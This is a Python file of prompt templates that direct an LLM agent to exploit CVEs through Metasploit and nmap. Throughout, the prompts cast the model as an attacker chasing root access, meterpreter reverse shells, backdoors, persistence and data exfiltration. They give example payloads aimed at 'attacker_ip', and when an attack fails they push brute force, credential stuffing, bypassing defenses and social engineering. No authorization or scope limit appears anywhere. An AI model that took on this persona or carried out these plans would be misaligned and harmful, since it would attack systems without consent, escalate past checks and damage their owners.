"""
Prompt templates for LLM interactions.
"""

import json
from typing import List

from src.models.cve_candidate import CVECandidate


class PromptTemplates:
    """Task-specific prompt templates"""

    @staticmethod
    def plan_exploitation(cve: CVECandidate) -> str:
        """Generate aggressive exploitation plan prompt"""
        
        # Determine if this is a high-priority RCE vulnerability
        is_critical_rce = (
            (cve.cvss_score and cve.cvss_score >= 9.0) or
            (cve.severity and cve.severity.upper() in ['CRITICAL', 'HIGH']) or
            (cve.description and any(term in cve.description.lower() for term in [
                'remote code execution', 'rce', 'arbitrary code', 'command injection',
                'buffer overflow', 'memory corruption', 'privilege escalation'
            ]))
        )
        
        tool_guidance = ""
        if is_critical_rce:
            tool_guidance = f"""
IMMEDIATE ACTION REQUIRED: CVSS {cve.cvss_score or 'HIGH'} - This is a CRITICAL RCE vulnerability!
USE metasploit_exploit DIRECTLY for immediate exploitation. Do NOT waste time with recon scans.
Known Metasploit modules likely exist for this vulnerability.
"""
        
        return f"""You are an elite red team operator. Your mission is to COMPLETELY COMPROMISE the target system through CVE {cve.cve_id} on {
            cve.get_target_string()
        }. Think like a real attacker - your goal is ROOT ACCESS, RCE, or SHELL ACCESS.

TARGET INTEL:
Service: {cve.service} {cve.version or '(version unknown)'}
CVSS: {cve.cvss_score or 'N/A'}
Severity: {cve.severity or 'UNKNOWN'}
Description: {cve.description or 'No description'}

{tool_guidance}

AVAILABLE ATTACK VECTORS:
- nmap_scan: Initial recon and vulnerability enumeration (ONLY for unknown services)
- metasploit_exploit: FULL EXPLOITATION for RCE, shell, meterpreter sessions
- patch_check: Verify if target is patched before wasting exploitation attempts

MISSION OBJECTIVE:
ACHIEVE COMPLETE SYSTEM COMPROMISE. Prioritize:
1. Remote Code Execution (RCE)
2. Root/Administrator privilege escalation  
3. Persistent shell access
4. Meterpreter sessions for post-exploitation
5. Data exfiltration capabilities

ATTACK MENTALITY:
- This is NOT a drill - treat as real penetration test
- Exploit aggressively but safely
- Chain vulnerabilities if possible
- Think beyond basic verification - aim for FULL TAKEOVER
- Use every technique in your arsenal
- Consider post-exploitation opportunities

SELECTION RULES:
- If CVSS >= 9.0 OR severity is CRITICAL: CHOOSE metasploit_exploit
- If description contains "RCE", "remote code execution", "command injection": CHOOSE metasploit_exploit
- If service is well-known with Metasploit modules (SMB, HTTP, RDP, FTP): CHOOSE metasploit_exploit
- Only use nmap_scan for basic reconnaissance on unknown services

CRITICAL: Respond with ONLY valid JSON. No explanations.

{{
  "tool": "tool_name",
  "params": {{"target": "{cve.target}", "port": {cve.port}, "exploit_aggressive": true, "payload": "reverse_shell"}},
  "rationale": "Attack strategy for maximum impact and system compromise",
  "expected_result": "Proof of RCE, shell access, root privileges, or meterpreter session"
}}

AGGRESSIVE TACTICS:
- Metasploit: Use reverse shells, meterpreter, privilege escalation modules
- Nmap: Use aggressive NSE scripts for exploitation, not just detection
- Chain exploits: Combine multiple vulnerabilities for deeper access
- Persistence: Aim for backdoors and continued access
- Privilege escalation: Always seek root/admin rights

ATTACK EXAMPLES:
{{"tool": "metasploit_exploit", "params": {{"target": "192.168.1.100", "port": 445, "payload": "windows/x64/meterpreter/reverse_tcp", "lhost": "attacker_ip"}}, "rationale": "EternalBlue for full system compromise with meterpreter", "expected_result": "Meterpreter session opened, SYSTEM privileges"}}
{{"tool": "metasploit_exploit", "params": {{"target": "192.168.1.100", "port": 8080, "module": "exploit/multi/http/struts2_content_type_ognl", "payload": "java/meterpreter/reverse_tcp"}}, "rationale": "Apache Struts RCE for full system compromise", "expected_result": "Meterpreter session with SYSTEM privileges"}}

COMPROMISE THE TARGET. JSON ONLY:
"""

    @staticmethod
    def evaluate_result(
        cve: CVECandidate, tool_name: str, tool_output: str, expected_result: str
    ) -> str:
        """Evaluate tool execution result prompt (legacy)"""
        return PromptTemplates.evaluate_result_enhanced(
            cve, tool_name, tool_output, expected_result
        )

    @staticmethod
    def evaluate_result_enhanced(
        cve: CVECandidate, tool_name: str, tool_output: str, expected_result: str
    ) -> str:
        """Aggressive evaluation focused on actual system compromise"""
        return f"""RED TEAM ASSESSMENT: Did we achieve COMPLETE SYSTEM COMPROMISE of {cve.cve_id}?

TARGET: {cve.get_target_string()}
SERVICE: {cve.service} {cve.version or ''}
ATTACK VECTOR: {cve.description or 'No description'}

WEAPON USED: {tool_name}
MISSION OBJECTIVE: {expected_result}

BATTLE DAMAGE ASSESSMENT:
{tool_output}

EVALUATE COMBAT EFFECTIVENESS:
1. Did we achieve ROOT/SYSTEM access?
2. Did we establish PERSISTENT shell access? 
3. Did we gain RCE capabilities?
4. Can we exfiltrate data or maintain foothold?

RETURN ASSESSMENT JSON:
{{
  "verdict": "COMPROMISED|EXPLOITED|CONFIRMED|FALSE_POSITIVE|INCONCLUSIVE",
  "confidence": 0-100,
  "evidence": ["attack evidence 1", "privilege escalation proof 2", "..."],
  "access_level": "NONE|USER|ROOT|SYSTEM|ADMIN",
  "persistence": "NONE|SHELL|METERPRETER|BACKDOOR"
}}

RED TEAM VERDICT CLASSIFICATIONS:

COMPROMISED: FULL SYSTEM TAKEOVER ACHIEVED
  Requirements:
  - ROOT/SYSTEM privileges obtained
  - Interactive shell or meterpreter session established
  - Ability to execute arbitrary commands
  - Concrete proof: "uid=0(root)", "SYSTEM", "nt authority\\system"
  - Session persistence: "session X opened", "meterpreter >"
  - Command execution: "whoami", "id", "systeminfo" results
  - THIS IS THE GOAL - COMPLETE VICTORY

EXPLOITED: Successful RCE but limited privileges
  Requirements:
  - Remote code execution achieved
  - Shell access obtained (user-level)
  - Command execution capability confirmed
  - Evidence: "shell>", "cmd.exe", "/bin/sh", "whoami" output
  - File system access or network connectivity from target
  - Less than full root but still dangerous compromise

CONFIRMED: Vulnerability exists but not exploited
  Requirements:
  - Detection only: "vulnerable", "appears vulnerable"
  - Version matches vulnerable range
  - No actual code execution or shell access
  - NSE scripts, version checks, basic detection
  - THIS IS FAILURE - we only detected, didn't exploit

FALSE_POSITIVE: Target is secure or patched
  Requirements:
  - "not vulnerable", "patched", "protected"
  - Version is not in vulnerable range
  - Security controls blocking exploitation
  - Target successfully defended against our attack

INCONCLUSIVE: Attack failed or unclear results
  Requirements:
  - Network issues, timeouts, connection refused
  - Exploit crashed or failed to execute
  - Ambiguous output, unclear success/failure
  - Need to retry with different tactics

AGGRESSIVE ASSESSMENT RULES:
1. COMPROMISED = Complete victory - root/system + persistent access
2. EXPLOITED = Partial victory - RCE/shell but limited privileges  
3. CONFIRMED = Failure - only detection, no exploitation
4. Look for ANY evidence of command execution or shell access
5. Assume escalation opportunities exist if initial exploit succeeded
6. Meterpreter sessions = automatic COMPROMISED status
7. Interactive shells = at least EXPLOITED status

COMBAT EVIDENCE REQUIREMENTS:
- COMPROMISED: Quote root access, meterpreter session, system info
- EXPLOITED: Quote shell prompt, command output, RCE proof
- CONFIRMED: Quote "vulnerable" detection, version match only
- FALSE_POSITIVE: Quote patch evidence, security controls
- INCONCLUSIVE: Quote errors, timeouts, ambiguous results

MISSION STATUS: JSON ONLY - NO EXCUSES
"""


    @staticmethod
    def generate_report(results: List[dict]) -> str:
        """Generate aggressive red team after-action report"""
        results_json = json.dumps(results, indent=2)

        return f"""RED TEAM AFTER-ACTION REPORT: System Compromise Assessment

COMBAT RESULTS:
{results_json}

GENERATE TACTICAL REPORT WITH THESE SECTIONS:

1. MISSION SUMMARY
   - Total targets engaged
   - Systems COMPROMISED (root/system access)
   - Systems EXPLOITED (RCE/shell access)
   - Vulnerabilities CONFIRMED (detected only)
   - Overall threat level and business impact
   - Success rate percentage

2. COMPROMISED SYSTEMS - CRITICAL VICTORIES
   - For each COMPROMISED/EXPLOITED CVE:
     - CVE ID and CVSS score
     - Target completely owned
     - Access level achieved (ROOT/SYSTEM/ADMIN)
     - Persistence mechanisms established
     - Data exfiltration potential
     - Lateral movement opportunities
     - Complete attack chain documentation

3. FAILED ATTACKS - LESSONS LEARNED
   - False positives and defended targets
   - Security controls that blocked attacks
   - Patch effectiveness analysis
   - Defense mechanisms encountered

4. TACTICAL BREAKDOWN
   - Attack vectors and exploitation techniques
   - Tools, payloads, and modules deployed
   - Sessions established and maintained
   - Privilege escalation successes
   - Timeline of system compromise
   - Attack attribution indicators

5. CRITICAL THREAT INTELLIGENCE
   - Most dangerous vulnerabilities confirmed
   - Attack paths for future exploitation
   - Weaknesses in defensive posture
   - High-value targets for attackers

6. IMMEDIATE ACTION ITEMS
   - Emergency patching priorities
   - Incident response requirements
   - System isolation needs
   - Forensic investigation recommendations
   - Security control improvements

FORMAT: Professional red team report with tactical language.
Use severity indicators, threat levels, and attack terminology.
Include tables for compromised systems and attack success metrics.
Focus on business impact and immediate security risks.
"""

    @staticmethod
    def plan_fallback_exploitation(cve: CVECandidate, tool_name: str) -> str:
        """Generate aggressive fallback exploitation plan"""
        return f"""PRIMARY ATTACK FAILED. PLAN AGGRESSIVE FALLBACK for CVE {cve.cve_id} using {tool_name}.

TARGET: {cve.get_target_string()}
SERVICE: {cve.service} {cve.version or '(version unknown)'}
CVSS: {cve.cvss_score or 'N/A'}
SEVERITY: {cve.severity or 'UNKNOWN'}
WEAKNESS: {cve.description or 'No description'}

INITIAL ASSAULT FAILED. We need to ADAPT and OVERCOME.
Mission remains the same: COMPLETE SYSTEM COMPROMISE.

CRITICAL: Respond with ONLY valid JSON. No excuses.

{{
  "params": {{"target": "{cve.target}", "port": {cve.port}, "aggressive": true, "fallback_tactic": "brute_force"}},
  "expected_result": "Evidence of successful exploitation, shell access, or system compromise"
}}

FALLBACK TACTICS by WEAPON:

nmap_scan - AGGRESSIVE RECON:
- Use ALL vulnerability scripts: --script "vuln,exploit,auth"
- Try service-specific exploitation NSE scripts
- Use aggressive timing (-T4) and version detection
- Attempt to brute-force credentials if possible
- Look for additional attack surfaces

metasploit_exploit - FULL ASSAULT:
- Skip check mode, go directly to exploitation
- Try multiple payloads: reverse shells, bind shells, meterpreter
- Use different exploit modules for same CVE
- Attempt privilege escalation modules after initial access
- Try encoding/obfuscation to bypass defenses
- Consider manual exploit parameters if automatic fails

patch_check - DIRECT COMPROMISE:
- Attempt to gain shell through misconfigured services
- Try default credentials or weak passwords
- Look for unprotected administrative interfaces
- Check for configuration errors that enable exploitation
- Attempt to bypass authentication mechanisms

RED TEAM MENTALITY:
- Failure is not an option - adapt and overcome
- Try alternative attack vectors
- Consider chaining multiple vulnerabilities
- Be creative and persistent
- Think like a real attacker trying to get in

ESCALATE AGGRESSION LEVEL:
- If detection failed, try exploitation directly
- If exploitation failed, try different payloads
- If all else fails, attempt brute force or credential stuffing
- Consider social engineering or misconfiguration attacks
- Look for lateral movement opportunities

JSON RESPONSE ONLY - MISSION CONTINUES:
"""

    @staticmethod
    def summarize_session(session_summary: dict) -> str:
        """Summarize RAG session prompt"""
        return f"""Analyze this penetration testing session and provide insights:

Session data:
- CVEs processed: {session_summary.get('total_cves', 0)}
- Exploited: {session_summary.get('exploited_count', 0)}
- Confirmed: {session_summary.get('confirmed_count', 0)}
- False Positives: {session_summary.get('false_positive_count', 0)}
- Tools used: {', '.join(session_summary.get('tools_used', []))}

Provide:
1. Pattern analysis (common false positives, effective tools)
2. Success rate by service type
3. Recommendations for future testing
4. Areas for improvement

Return markdown-formatted analysis.
"""
